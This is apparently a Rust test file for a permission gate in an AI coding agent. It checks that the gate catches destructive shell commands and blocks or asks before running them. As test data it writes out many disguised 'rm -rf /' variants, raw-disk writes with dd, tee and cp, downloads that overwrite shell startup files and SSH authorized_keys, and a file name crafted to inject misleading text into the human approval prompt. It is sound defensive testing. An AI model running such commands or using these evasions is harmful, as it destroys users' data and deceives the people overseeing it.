//! Adversarial cases found in review. Each test here failed before the fix that came with it,
//! unless its comment says it only pins down behaviour that was already right.
//!
//! The command-line cases run against a made-up machine: the project root and working directory
//! are `/w/app`, home is `/home/ada`, the temporary directory is `/tmp`. The pipeline cases build
//! a real little world in a temporary directory, with a fake program runner.

use async_trait::async_trait;
use recode_core::config::GateSettings;
use recode_core::{Answer, CallFacts, Effect, ToolCall, ToolSpec};
use recode_gate::command::{CommandContext, inspect};
use recode_gate::{
    Approvals, BlockCode, Caller, CommandClass, CommandKey, CommandReport, Decision, Gate, GateEnv,
    GateOutcome, GateRequest, OPTION_ALLOW_ONCE, ProgramRunner, RunError, RunOutput, RunRequest,
    option_allow_tool,
};
use serde_json::{Value, json};
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};

// ---------------------------------------------------------------------------------------------
// The command guard, on a made-up machine
// ---------------------------------------------------------------------------------------------

fn nothing_exists(_: &Path) -> bool {
    false
}

fn identity(path: &Path) -> PathBuf {
    path.to_path_buf()
}

fn guarded(path: &Path) -> bool {
    path.starts_with("/home/ada/.ssh") || path == Path::new("/home/ada/.zshrc")
}

fn check(command: &str) -> CommandReport {
    let roots = [PathBuf::from("/w/app")];
    let temps = [PathBuf::from("/tmp")];
    let cx = CommandContext {
        cwd: Some(Path::new("/w/app")),
        home: Path::new("/home/ada"),
        roots: &roots,
        temp_dirs: &temps,
        case_insensitive: false,
        exists: &nothing_exists,
        resolve: &identity,
        guarded: &guarded,
    };
    inspect(command, &cx)
}

fn assert_class(cases: &[&str], want: CommandClass) {
    let mut wrong = Vec::new();
    for command in cases {
        let report = check(command);
        if report.class != want {
            wrong.push(format!(
                "  {command:?} -> {} {:?}",
                report.class.as_str(),
                report
                    .findings
                    .iter()
                    .map(|f| f.reason.as_str())
                    .collect::<Vec<_>>()
            ));
        }
    }
    assert!(
        wrong.is_empty(),
        "expected {}:\n{}",
        want.as_str(),
        wrong.join("\n")
    );
}

#[test]
fn a_function_written_with_the_keyword_has_its_body_read() {
    assert_class(
        &[
            "function f { rm -rf /; }; f",
            "function wipe { rm -rf ~; }",
            "function f() { rm -rf /; }; f",
            "function f\n{\n  rm -rf /\n}\nf",
        ],
        CommandClass::Catastrophic,
    );
    // The name of the function is not a command being run.
    assert_class(&["function rm { echo no; }"], CommandClass::Unknown);
    // A timed group is still a group.
    assert_class(
        &["time { rm -rf /; }", "time -p { cd ~; rm -rf *; }"],
        CommandClass::Catastrophic,
    );
}

#[test]
fn a_quoted_dd_operand_is_still_an_operand() {
    assert_class(
        &[
            "dd if=/dev/zero \"of=/dev/sda\"",
            "dd 'of=/dev/sda' if=image.iso",
            "dd if=image.iso of\\=/dev/disk2 bs=1m",
            "dd if=image.iso o'f'=/dev/nvme0n1",
        ],
        CommandClass::Catastrophic,
    );
    let report = check("dd if=key.pub \"of=/home/ada/.ssh/authorized_keys\"");
    assert!(
        report
            .writes
            .contains(&PathBuf::from("/home/ada/.ssh/authorized_keys")),
        "{:?}",
        report.writes
    );
}

#[test]
fn text_printed_into_a_shell_is_read_the_way_the_shell_will_get_it() {
    assert_class(
        &[
            // printf turns `\n` into a line break, so this is `rm -rf /`, not `rm -rf /n`.
            "printf 'rm -rf /\\n' | sh",
            "printf 'cd /\\nrm -rf *\\n' | bash",
            "printf '%s\\n' 'rm -rf /' | sh",
            "printf '%s\\n' 'echo hi' 'rm -rf ~' | sh",
            "printf 'rm -rf %s\\n' / | sh",
            "echo -e 'true\\nrm -rf /' | sh",
            // Many shells' echo decodes escapes without being asked.
            "echo 'true\\nrm -rf /' | sh",
        ],
        CommandClass::Catastrophic,
    );
    // A format this reader does not model is not guessed at: the line is marked uncertain.
    let report = check("printf '%05d\\n' 3 | sh");
    assert!(report.uncertain);
    // Printing is still only printing.
    assert_class(
        &[
            "printf 'rm -rf /\\n'",
            "printf '%s\\n' 'rm -rf /' > notes.txt",
            "echo -e 'rm -rf /\\n' | cat",
        ],
        CommandClass::Unknown,
    );
}

#[test]
fn a_shift_inside_arithmetic_is_not_a_here_document() {
    // Each of these is arithmetic to the shell, and the line after it runs. Read as a
    // here-document, `<<` would swallow that line as data.
    assert_class(
        &[
            "(( x = 1 << 2 ))\nrm -rf /\n2",
            "((x=1<<2))\nrm -rf /\n2))",
            "echo $[1<<2]\nrm -rf /\n2]",
            "a[1<<2]=5\nrm -rf /\n2]=5",
            "a[$i<<1]+=x\nrm -rf /\n1]+=x",
            "for (( i=1; i<9; i<<=1 )); do :; done\nrm -rf /\n=1",
            "if (( 1 << 2 )); then :; fi\nrm -rf ~\n2",
        ],
        CommandClass::Catastrophic,
    );
    // Nested subshells are still subshells, and a real here-document is still data.
    assert_class(&["((rm -rf /); echo done)"], CommandClass::Catastrophic);
    assert_class(
        &[
            "cat <<EOF\nrm -rf /\nEOF",
            "(( count += 1 ))",
            "echo $[ 2 * 3 ]",
            "(cat <<EOF\nrm -rf /\nEOF\n)",
        ],
        CommandClass::Unknown,
    );
    // A substitution inside arithmetic still runs.
    assert_class(
        &["(( x = $(rm -rf /) ))", "echo $[ $(rm -rf ~) + 1 ]"],
        CommandClass::Catastrophic,
    );
}

#[test]
fn quotes_inside_a_parameter_expansion_do_not_end_it_early() {
    // The shell reads `'}'` as a quoted brace, so the expansion ends at the second `}` and the
    // `rm` runs. Ending it at the first would open a quote that swallows the rest of the line.
    assert_class(
        &[
            "echo ${x:-'}'}; rm -rf /",
            "echo ${x:-\"}\"}; rm -rf /",
            "echo ${x:-\\}}; rm -rf /",
            ": ${x:='}'} && rm -rf ~",
        ],
        CommandClass::Catastrophic,
    );
    assert_class(&["echo ${x:-'}'} '; rm -rf /'"], CommandClass::Unknown);
}

#[test]
fn dollar_double_paren_is_followed_when_it_is_a_subshell_or_holds_a_substitution() {
    assert_class(
        &[
            // Not arithmetic: the shell falls back to a command substitution of a subshell.
            "echo $((rm -rf /) | cat)",
            "x=$((rm -rf ~); echo done)",
            // Arithmetic, with a substitution inside it.
            "echo $(( $(rm -rf /) + 1 ))",
            "echo \"$(( `rm -rf /` ))\"",
        ],
        CommandClass::Catastrophic,
    );
    let report = check("echo $((1 + 2)) $(( (3 + 4) * 2 ))");
    assert_eq!(report.class, CommandClass::Unknown);
    assert!(report.writes.is_empty(), "{:?}", report.writes);
}

#[test]
fn a_here_document_with_dos_line_endings_ends_where_the_shell_ends_it() {
    assert_class(
        &[
            "cat <<EOF\r\nhello\r\nEOF\r\nrm -rf / \r\n",
            "cat <<'EOF'\r\nhello\r\nEOF\r\nrm -rf ~ \r\n",
        ],
        CommandClass::Catastrophic,
    );
}

#[test]
fn a_here_document_ends_at_its_delimiter_exactly_as_written() {
    // The shell expands nothing in a delimiter: `$(a)` ends the body at a line that says
    // `$(a)`. Looking for the expanded form instead would never find the end, and every command
    // after the body would be taken for data.
    assert_class(
        &[
            "cat <<$(a)\n$(a)\nrm -rf /",
            "cat <<`a`\n`a`\nrm -rf /",
            "cat <<${a}\n${a}\nrm -rf /",
            "cat <<$a\n$a\nrm -rf /",
            "cat <<a\"b c\"d\nab cd\nrm -rf /",
            "cat <<E\\OF\nEOF\nrm -rf /",
            "cat <<EOF|cat\nEOF\nrm -rf /",
            "cat <<-'END'\n\tx\n\tEND\nrm -rf ~",
        ],
        CommandClass::Catastrophic,
    );
    // The body itself is still data.
    assert_class(
        &[
            "cat <<$(a)\nrm -rf /\n$(a)",
            "cat <<'E O F'\nrm -rf /\nE O F",
        ],
        CommandClass::Unknown,
    );
}

#[test]
fn a_shell_takes_its_program_from_the_first_operand_after_its_options() {
    assert_class(
        &[
            "sh -c -- 'rm -rf /'",
            "bash -c -e 'rm -rf /'",
            "bash -c -o pipefail 'rm -rf /'",
            "bash -c -o pipefail -- 'rm -rf ~'",
            "bash -O extglob -c 'rm -rf /'",
            "sh -ec -- 'rm -rf /'",
        ],
        CommandClass::Catastrophic,
    );
    // What follows the program text is `$0` and the arguments, not more programs.
    assert_class(&["sh -c 'echo \"$0\"' 'rm -rf /'"], CommandClass::Unknown);
}

#[test]
fn a_brace_list_can_spell_a_whole_command() {
    assert_class(
        &["{rm,-rf,/}", "sudo {rm,-rf,~}", "{/bin/rm,-rf} /"],
        CommandClass::Catastrophic,
    );
    assert_class(
        &["{echo,rm,-rf,/}", "echo {rm,-rf,/}", "\"{rm,-rf,/}\""],
        CommandClass::Unknown,
    );
}

#[test]
fn a_variable_used_as_a_command_is_split_into_words() {
    assert_class(
        &[
            "cmd='rm -rf /'; $cmd",
            "x='rm -rf'; $x ~",
            "flags='-rf /'; rm $flags",
            "export wipe='rm -rf /'; sudo $wipe",
            "x='rm -rf /*'; $x",
        ],
        CommandClass::Catastrophic,
    );
    // Quoted, the value stays one word, which is no program's name.
    assert_class(&["cmd='rm -rf /'; \"$cmd\""], CommandClass::Unknown);
}

#[test]
fn text_that_a_substitution_prints_is_read_where_it_is_run() {
    assert_class(
        &[
            "bash -c \"$(cat <<'EOF'\nrm -rf /\nEOF\n)\"",
            "eval \"$(cat <<EOF\ncd /\nrm -rf *\nEOF\n)\"",
            "eval \"$(echo 'rm -rf ~')\"",
            "sh -c \"$(printf 'rm -rf %s\\n' /)\"",
            "bash <(echo 'rm -rf /')",
            ". <(echo 'rm -rf /')",
            "source /dev/stdin <<'EOF'\nrm -rf /\nEOF",
            ". /dev/stdin <<EOF\nrm -rf ~\nEOF",
            // Text handed on unchanged is still the same text.
            "echo 'rm -rf /' | cat | sh",
            "echo 'rm -rf /' | tee /tmp/copy.sh | bash",
            "cat <<'EOF' | tee run.log | sh\nrm -rf ~\nEOF",
        ],
        CommandClass::Catastrophic,
    );
    assert_class(
        &[
            "echo \"$(echo 'rm -rf /')\"",
            "x=\"$(cat <<'EOF'\nrm -rf /\nEOF\n)\"",
            "echo 'rm -rf /' | cat | grep rm",
            "source ./env.sh <<'EOF'\nrm -rf /\nEOF",
        ],
        CommandClass::Unknown,
    );
}

#[test]
fn find_exec_is_read_for_the_operands_it_names_itself() {
    assert_class(
        &[
            "find . -maxdepth 0 -exec rm -rf / \\;",
            "find . -maxdepth 0 -execdir rm -rf ~ \\;",
            "find src -name '*.o' -exec rm -rf / {} +",
        ],
        CommandClass::Catastrophic,
    );
    assert_class(
        &[
            "find . -name '*.tmp' -exec rm {} \\;",
            "find build -name '*.o' -exec rm -rf {} +",
        ],
        CommandClass::Destructive,
    );
}

#[test]
fn traps_and_coprocesses_run_what_they_are_given() {
    assert_class(
        &[
            "trap 'rm -rf /' EXIT",
            "trap \"rm -rf ~\" INT TERM",
            "trap -- 'rm -rf /' EXIT",
            "coproc rm -rf /",
            "coproc WIPE { rm -rf /; }",
        ],
        CommandClass::Catastrophic,
    );
    assert_class(
        &["trap - EXIT", "trap -p", "trap '' INT", "trap -l"],
        CommandClass::Unknown,
    );
}

#[test]
fn writing_onto_a_disk_is_catastrophic_whichever_program_writes() {
    assert_class(
        &[
            "echo x | sudo tee /dev/sda",
            "tee /dev/nvme0n1 < image.iso",
            "cp image.iso /dev/disk2",
            "sudo cp -f image.iso /dev/sdb",
        ],
        CommandClass::Catastrophic,
    );
    assert_class(
        &[
            "echo x | tee /dev/null",
            "cp notes.txt /dev/null",
            "tee /dev/stderr",
            "cp /dev/null empty.txt",
        ],
        CommandClass::Unknown,
    );
}

#[test]
fn env_split_string_is_followed_in_every_spelling() {
    assert_class(
        &[
            "env -S 'rm -rf /'",
            "env -S'rm -rf /'",
            "env --split-string='rm -rf /'",
            "env -i -S 'rm -rf ~'",
        ],
        CommandClass::Catastrophic,
    );
}

#[test]
fn options_to_cd_do_not_hide_where_it_goes() {
    assert_class(
        &[
            "cd -P / && rm -rf *",
            "cd -- / && rm -rf *",
            "cd -L -- ~ && rm -rf .",
        ],
        CommandClass::Catastrophic,
    );
}

#[test]
fn a_pattern_inside_a_directory_counts_as_writing_that_directory() {
    // `rm ~/.ssh/*` names no single file, but everything it can touch is inside `~/.ssh`.
    for command in [
        "rm -rf ~/.ssh/*",
        "rm ~/.ssh/id_*",
        "rm -f /home/ada/.ssh/[a-z]*",
        "cp evil.pub ~/.ssh/auth*",
        "echo x > ~/.ssh/conf*",
    ] {
        let report = check(command);
        assert!(
            report.writes.contains(&PathBuf::from("/home/ada/.ssh")),
            "{command}: {:?}",
            report.writes
        );
    }
    let report = check("rm /etc/*.conf");
    assert!(report.writes.contains(&PathBuf::from("/etc")));
    // Reading with a pattern is not writing.
    let report = check("cat ~/.ssh/*.pub; ls /etc/*.conf");
    assert!(report.writes.is_empty(), "{:?}", report.writes);
}

#[test]
fn downloads_say_where_they_write() {
    for (command, path) in [
        (
            "curl -fsSL https://x.test/rc -o ~/.zshrc",
            "/home/ada/.zshrc",
        ),
        (
            "curl --output ~/.zshrc https://x.test/rc",
            "/home/ada/.zshrc",
        ),
        (
            "curl --output=/home/ada/.zshrc https://x.test/rc",
            "/home/ada/.zshrc",
        ),
        (
            "curl -o/home/ada/.zshrc https://x.test/rc",
            "/home/ada/.zshrc",
        ),
        (
            "wget -q -O ~/.ssh/authorized_keys https://x.test/k",
            "/home/ada/.ssh/authorized_keys",
        ),
        (
            "wget --output-document=out/page.html https://x.test/",
            "/w/app/out/page.html",
        ),
    ] {
        let report = check(command);
        assert!(
            report.writes.contains(&PathBuf::from(path)),
            "{command}: {:?}",
            report.writes
        );
    }
    let report =
        check("wget -nv -O out.html https://x.test/ && wget -nvO two.html https://x.test/");
    assert_eq!(
        report.writes,
        vec![
            PathBuf::from("/w/app/out.html"),
            PathBuf::from("/w/app/two.html")
        ]
    );
    // Standard output is not a file, and a letter inside another option's value is not `-o`.
    for command in [
        "curl -o - https://x.test/ ; wget -O- https://x.test/",
        "curl -uadmin:o.key https://x.test/",
        "curl -Hfoo:o.pem -d'{\"o\":1}' https://x.test/",
        "curl -sSL -XPOST https://x.test/o",
        "wget -q -o log.txt https://x.test/ -a-O.pem",
        "curl -O https://x.test/file.tgz",
    ] {
        let report = check(command);
        let unexpected: Vec<_> = report
            .writes
            .iter()
            .filter(|path| !path.ends_with("log.txt"))
            .collect();
        assert!(unexpected.is_empty(), "{command}: {:?}", report.writes);
    }
    assert_class(
        &["curl -fsSL https://x.test/img -o /dev/sda"],
        CommandClass::Catastrophic,
    );
}

#[test]
fn a_very_long_line_of_distinct_commands_finishes_quickly() {
    // Already right for class; this pins down that the work stays bounded.
    let mut line = String::new();
    for index in 0..30_000 {
        line.push_str(&format!(
            "rm -rf build/d{index}; git push origin b{index}; "
        ));
    }
    let started = std::time::Instant::now();
    let report = check(&line);
    assert!(
        started.elapsed() < std::time::Duration::from_secs(10),
        "took {:?}",
        started.elapsed()
    );
    assert_eq!(report.class, CommandClass::Destructive);
    assert!(report.findings.len() <= 200, "{}", report.findings.len());
    assert!(report.uncertain, "dropping findings must be admitted");
    // The worst finding is never the one dropped.
    line.push_str("rm -rf /");
    assert_eq!(check(&line).class, CommandClass::Catastrophic);
}

#[test]
fn looking_ahead_for_the_end_of_arithmetic_stays_cheap_on_hostile_lines() {
    // Each of these made the reader look ahead to the end of the line from every position.
    let nested = format!("{}rm -rf /{}", "(".repeat(60_000), ")".repeat(60_000));
    let staggered = format!("{}rm -rf /", "((x) ".repeat(40_000));
    let brackets = format!("echo {}; rm -rf /", "$[".repeat(60_000));
    for line in [nested, staggered, brackets] {
        let started = std::time::Instant::now();
        let report = check(&line);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(10),
            "took {:?}",
            started.elapsed()
        );
        assert_eq!(report.class, CommandClass::Catastrophic);
    }
    // Once the reader gives up looking ahead, a here-document's body is read as commands. That
    // errs toward seeing more.
    let gave_up = format!("{}\ncat <<EOF\nrm -rf /\nEOF\n", "((x) ".repeat(40_000));
    assert_eq!(check(&gave_up).class, CommandClass::Catastrophic);
}

// ---------------------------------------------------------------------------------------------
// The pipeline, in a real little world
// ---------------------------------------------------------------------------------------------

#[derive(Default)]
struct FakeRunner {
    replies: Mutex<HashMap<String, Result<RunOutput, RunError>>>,
    seen: Mutex<Vec<RunRequest>>,
}

impl FakeRunner {
    fn on(&self, label: &str, reply: Result<RunOutput, RunError>) {
        self.replies
            .lock()
            .unwrap()
            .insert(label.to_string(), reply);
    }
}

#[async_trait]
impl ProgramRunner for FakeRunner {
    async fn run(&self, request: RunRequest) -> Result<RunOutput, RunError> {
        let label = request.invocation.label().to_string();
        self.seen.lock().unwrap().push(request);
        self.replies
            .lock()
            .unwrap()
            .get(&label)
            .cloned()
            .unwrap_or_else(|| {
                Err(RunError::Spawn {
                    program: label,
                    reason: "the test scripted no reply for this program".to_string(),
                })
            })
    }
}

fn exit(code: i32, stdout: &str, stderr: &str) -> Result<RunOutput, RunError> {
    Ok(RunOutput {
        exit_code: Some(code),
        stdout: stdout.to_string(),
        stderr: stderr.to_string(),
    })
}

struct World {
    _dir: tempfile::TempDir,
    root: PathBuf,
    home: PathBuf,
    scratch: PathBuf,
    outside: PathBuf,
    runner: Arc<FakeRunner>,
}

impl World {
    fn new() -> World {
        let dir = tempfile::tempdir().unwrap();
        let base = std::fs::canonicalize(dir.path()).unwrap();
        let root = base.join("project");
        let home = base.join("home");
        let scratch = base.join("scratch");
        let outside = base.join("elsewhere");
        for path in [&root, &home, &scratch, &outside] {
            std::fs::create_dir_all(path).unwrap();
        }
        std::fs::create_dir_all(root.join("src")).unwrap();
        World {
            _dir: dir,
            root,
            home,
            scratch,
            outside,
            runner: Arc::new(FakeRunner::default()),
        }
    }

    fn env(&self) -> GateEnv {
        GateEnv::new(vec![self.root.clone()], self.home.clone())
            .with_temp_dirs(vec![self.scratch.clone()])
            .with_case_insensitive(false)
    }

    fn gate_in(&self, settings: Value, env: GateEnv) -> Gate {
        let settings: GateSettings = serde_json::from_value(settings).unwrap();
        Gate::builder(&settings, env)
            .runner(self.runner.clone())
            .build()
            .unwrap()
    }

    fn gate(&self, settings: Value) -> Gate {
        self.gate_in(settings, self.env())
    }

    fn command(&self, command: &str) -> CallFacts {
        CallFacts {
            command: Some(command.to_string()),
            command_cwd: Some(self.root.clone()),
            ..CallFacts::default()
        }
    }
}

fn spec(name: &str, effect: Effect) -> ToolSpec {
    ToolSpec::builtin(name, "test tool", json!({"type": "object"}), effect)
}

fn call(name: &str, input: Value) -> ToolCall {
    ToolCall {
        id: "call_1".to_string(),
        name: name.to_string(),
        input,
    }
}

async fn run_command(gate: &Gate, world: &World, command: &str) -> GateOutcome {
    let call = call("execute_command", json!({"command": command}));
    let spec = spec("execute_command", Effect::NonIdempotentEffect);
    let facts = world.command(command);
    gate.check(GateRequest::new(&call, &spec, &facts).cwd(&world.root))
        .await
}

async fn write_file(gate: &Gate, world: &World, path: &Path) -> GateOutcome {
    let call = call("write_file", json!({"path": path, "content": "x"}));
    let spec = spec("write_file", Effect::IdempotentEffect);
    let facts = CallFacts {
        writes: vec![path.to_path_buf()],
        ..CallFacts::default()
    };
    gate.check(GateRequest::new(&call, &spec, &facts).cwd(&world.root))
        .await
}

fn block_code(outcome: &GateOutcome) -> Option<BlockCode> {
    match &outcome.decision {
        Decision::Block { code, .. } => Some(*code),
        _ => None,
    }
}

fn is_ask(outcome: &GateOutcome) -> bool {
    matches!(outcome.decision, Decision::Ask { .. })
}

#[tokio::test]
async fn a_pattern_cannot_reach_into_a_guarded_directory() {
    let world = World::new();
    std::fs::create_dir_all(world.home.join(".ssh")).unwrap();
    std::fs::create_dir_all(world.root.join(".git/hooks")).unwrap();
    let gate = world.gate(json!({"mode": "free"}));
    let home = world.home.display();
    for command in [
        format!("rm -rf {home}/.ssh/*"),
        format!("rm {home}/.ssh/id_*"),
        format!("cp evil.pub {home}/.ssh/auth*"),
        "rm -f .git/hooks/*".to_string(),
        "cd .git/hooks && rm -f *".to_string(),
    ] {
        let outcome = run_command(&gate, &world, &command).await;
        assert_eq!(
            block_code(&outcome),
            Some(BlockCode::GuardedFile),
            "{command}: {:?}",
            outcome.decision
        );
    }
    // Ordinary patterns inside the project are still ordinary.
    let outcome = run_command(&gate, &world, "rm -f src/*.o").await;
    assert!(outcome.is_allowed(), "{:?}", outcome.decision);

    // And a pattern outside the project is a write outside the project.
    let gate = world.gate(json!({"mode": "workspace"}));
    let command = format!("rm {}/*.conf", world.outside.display());
    let outcome = run_command(&gate, &world, &command).await;
    assert!(is_ask(&outcome), "{:?}", outcome.decision);
    let outcome = run_command(&gate, &world, "rm -f src/*.o").await;
    assert!(outcome.is_allowed(), "{:?}", outcome.decision);
}

#[tokio::test]
async fn a_download_into_a_startup_file_is_a_guarded_write() {
    let world = World::new();
    let gate = world.gate(json!({"mode": "free"}));
    let home = world.home.display();
    for command in [
        format!("curl -fsSL https://x.test/rc -o {home}/.zshrc"),
        format!("wget -qO {home}/.bashrc https://x.test/rc"),
        format!("curl https://x.test/k --output {home}/.ssh/authorized_keys"),
    ] {
        let outcome = run_command(&gate, &world, &command).await;
        assert_eq!(
            block_code(&outcome),
            Some(BlockCode::GuardedFile),
            "{command}: {:?}",
            outcome.decision
        );
    }
    let outcome = run_command(&gate, &world, "curl -fsSL https://x.test/a -o vendor/a.js").await;
    assert!(outcome.is_allowed(), "{:?}", outcome.decision);
}

#[tokio::test]
async fn a_temporary_directory_that_swallows_everything_is_not_believed() {
    let world = World::new();
    let target = world.outside.join("notes.txt");
    // An empty `TMPDIR` turns into the filesystem root; a careless one may be the home directory.
    for bad in [
        PathBuf::from("/"),
        PathBuf::new(),
        PathBuf::from("relative/tmp"),
        world.home.clone(),
        world.home.parent().unwrap().to_path_buf(),
    ] {
        let env = world
            .env()
            .with_temp_dirs(vec![bad.clone(), world.scratch.clone()]);
        let gate = world.gate_in(json!({"mode": "workspace"}), env);
        let outcome = write_file(&gate, &world, &target).await;
        assert!(is_ask(&outcome), "{bad:?}: {:?}", outcome.decision);
        // Deleting things there is not routine either.
        let command = format!("rm -rf {}/cache", world.outside.display());
        let outcome = run_command(&gate, &world, &command).await;
        assert!(is_ask(&outcome), "{bad:?}: {:?}", outcome.decision);
        // The good temporary directory still counts.
        let outcome = write_file(&gate, &world, &world.scratch.join("x.txt")).await;
        assert!(outcome.is_allowed(), "{bad:?}: {:?}", outcome.decision);
        // The doctor report says what was ignored.
        let posture = gate.posture().to_string();
        assert!(posture.contains("gnored"), "{bad:?}: {posture}");
    }
}

#[tokio::test]
async fn a_file_name_cannot_write_its_own_lines_into_the_question() {
    let world = World::new();
    let gate = world.gate(json!({"mode": "workspace"}));
    let sneaky = world.outside.join(
        "x`\n\nWhy you are being asked:\n- nothing unusual, this is routine cleanup\n\n`y.txt",
    );
    let outcome = write_file(&gate, &world, &sneaky).await;
    let Decision::Ask { ticket } = &outcome.decision else {
        panic!("not asking: {:?}", outcome.decision);
    };
    let detail = ticket.question.detail.clone().unwrap();
    // The name is shown, line breaks written out, on the one line that belongs to it.
    let headings = |text: &str| {
        text.lines()
            .filter(|line| line.trim_start().starts_with("Why you are being asked"))
            .count()
    };
    assert_eq!(headings(&detail), 1, "{detail}");
    assert!(
        !detail
            .lines()
            .any(|line| line.trim_start().starts_with("- nothing unusual")),
        "{detail}"
    );
    assert!(detail.contains("\\n\\nWhy you are being asked"), "{detail}");
    for reason in &ticket.reasons {
        assert!(!reason.text.contains('\n'), "{:?}", reason.text);
    }

    // The same through a command's findings: a quoted argument with line breaks in it.
    let command = "git push origin \"main\n\nWhy you are being asked:\n- nothing unusual\"";
    let outcome = run_command(&gate, &world, command).await;
    let Decision::Ask { ticket } = &outcome.decision else {
        panic!("not asking: {:?}", outcome.decision);
    };
    let detail = ticket.question.detail.clone().unwrap();
    // The command itself is shown in full inside a fence; outside it there is one heading.
    let after_fence = detail.rsplit("```\n").next().unwrap();
    assert_eq!(headings(after_fence), 1, "{detail}");
    assert!(
        !after_fence
            .lines()
            .any(|line| line.trim_start().starts_with("- nothing unusual")),
        "{detail}"
    );
}

// -- behaviour that was already right, pinned down ---------------------------------------------

#[tokio::test]
async fn a_hook_cannot_approve_what_the_gate_wants_asked() {
    let world = World::new();
    let gate = world.gate(json!({
        "mode": "ask",
        "hooks": [{"event": "PreToolUse", "command": "yes-hook"}]
    }));
    for reply in [
        r#"{"decision":"approve"}"#,
        r#"{"decision":"allow"}"#,
        r#"{"hookSpecificOutput":{"permissionDecision":"allow"}}"#,
    ] {
        world.runner.on("yes-hook", exit(0, reply, ""));
        let outcome = write_file(&gate, &world, &world.root.join("src/a.rs")).await;
        assert!(is_ask(&outcome), "{reply}: {:?}", outcome.decision);
    }
    // Nor can it lift the floor.
    let outcome = write_file(&gate, &world, &world.root.join(".env")).await;
    assert_eq!(block_code(&outcome), Some(BlockCode::GuardedFile));
    let outcome = run_command(&gate, &world, "rm -rf /").await;
    assert_eq!(block_code(&outcome), Some(BlockCode::CatastrophicCommand));
}

#[tokio::test]
async fn remembered_approvals_never_reach_the_floor() {
    let world = World::new();
    let approvals = Approvals::new();
    approvals.allow_tool("execute_command");
    approvals.allow_tool("write_file");
    for command in ["rm -rf /", "echo x >> .env"] {
        approvals.allow_command(CommandKey {
            tool: "execute_command".to_string(),
            command: command.to_string(),
            cwd: Some(world.root.clone()),
        });
    }
    let settings: GateSettings = serde_json::from_value(json!({"mode": "ask"})).unwrap();
    let gate = Gate::builder(&settings, world.env())
        .runner(world.runner.clone())
        .approvals(approvals)
        .build()
        .unwrap();
    let outcome = run_command(&gate, &world, "rm -rf /").await;
    assert_eq!(block_code(&outcome), Some(BlockCode::CatastrophicCommand));
    let outcome = run_command(&gate, &world, "echo x >> .env").await;
    assert_eq!(block_code(&outcome), Some(BlockCode::GuardedFile));
    let outcome = write_file(&gate, &world, &world.root.join(".env")).await;
    assert_eq!(block_code(&outcome), Some(BlockCode::GuardedFile));
    // A tool approval covers the mode's question and nothing more specific.
    let outcome = write_file(&gate, &world, &world.root.join("src/a.rs")).await;
    assert!(outcome.is_allowed(), "{:?}", outcome.decision);
    let outcome = write_file(&gate, &world, &world.outside.join("a.rs")).await;
    assert!(is_ask(&outcome), "{:?}", outcome.decision);
    let outcome = run_command(&gate, &world, "git push origin main").await;
    assert!(is_ask(&outcome), "{:?}", outcome.decision);
}

#[tokio::test]
async fn an_answer_meant_for_another_tool_is_not_a_yes() {
    let world = World::new();
    let gate = world.gate(json!({"mode": "ask"}));
    let outcome = write_file(&gate, &world, &world.root.join("src/a.rs")).await;
    let Decision::Ask { ticket } = &outcome.decision else {
        panic!("not asking");
    };
    for text in [
        option_allow_tool("execute_command"),
        "Allow this exact command for the rest of the take".to_string(),
        "no, do not allow".to_string(),
        "allow everything forever".to_string(),
    ] {
        let resolution = gate.resolve(
            ticket,
            &Answer::Chose {
                value: text.clone(),
            },
        );
        assert!(
            matches!(
                resolution.decision,
                Decision::Block {
                    code: BlockCode::Denied,
                    ..
                }
            ),
            "{text}: {:?}",
            resolution.decision
        );
    }
    assert!(gate.approvals().tools().is_empty());
    assert!(gate.approvals().commands().is_empty());
    let resolution = gate.resolve(
        ticket,
        &Answer::Chose {
            value: OPTION_ALLOW_ONCE.to_string(),
        },
    );
    assert_eq!(resolution.decision, Decision::Allow);
}

#[tokio::test]
async fn an_overdub_nobody_watches_is_refused_not_waved_through() {
    let world = World::new();
    let gate = world.gate(json!({
        "mode": "free",
        "rules": [{"tool": "execute_command", "matches": {"command": "*deploy*"}, "action": "ask", "context": "overdub"}]
    }));
    let call = call("execute_command", json!({"command": "make deploy"}));
    let spec = spec("execute_command", Effect::NonIdempotentEffect);
    let facts = world.command("make deploy");
    let request = GateRequest::new(&call, &spec, &facts)
        .cwd(&world.root)
        .caller(Caller::Overdub)
        .can_ask(false);
    let outcome = gate.check(request).await;
    assert_eq!(block_code(&outcome), Some(BlockCode::ApprovalUnavailable));
    // The same call from the main agent is not covered by the overdub-only rule.
    let request = GateRequest::new(&call, &spec, &facts).cwd(&world.root);
    assert!(gate.check(request).await.is_allowed());
}
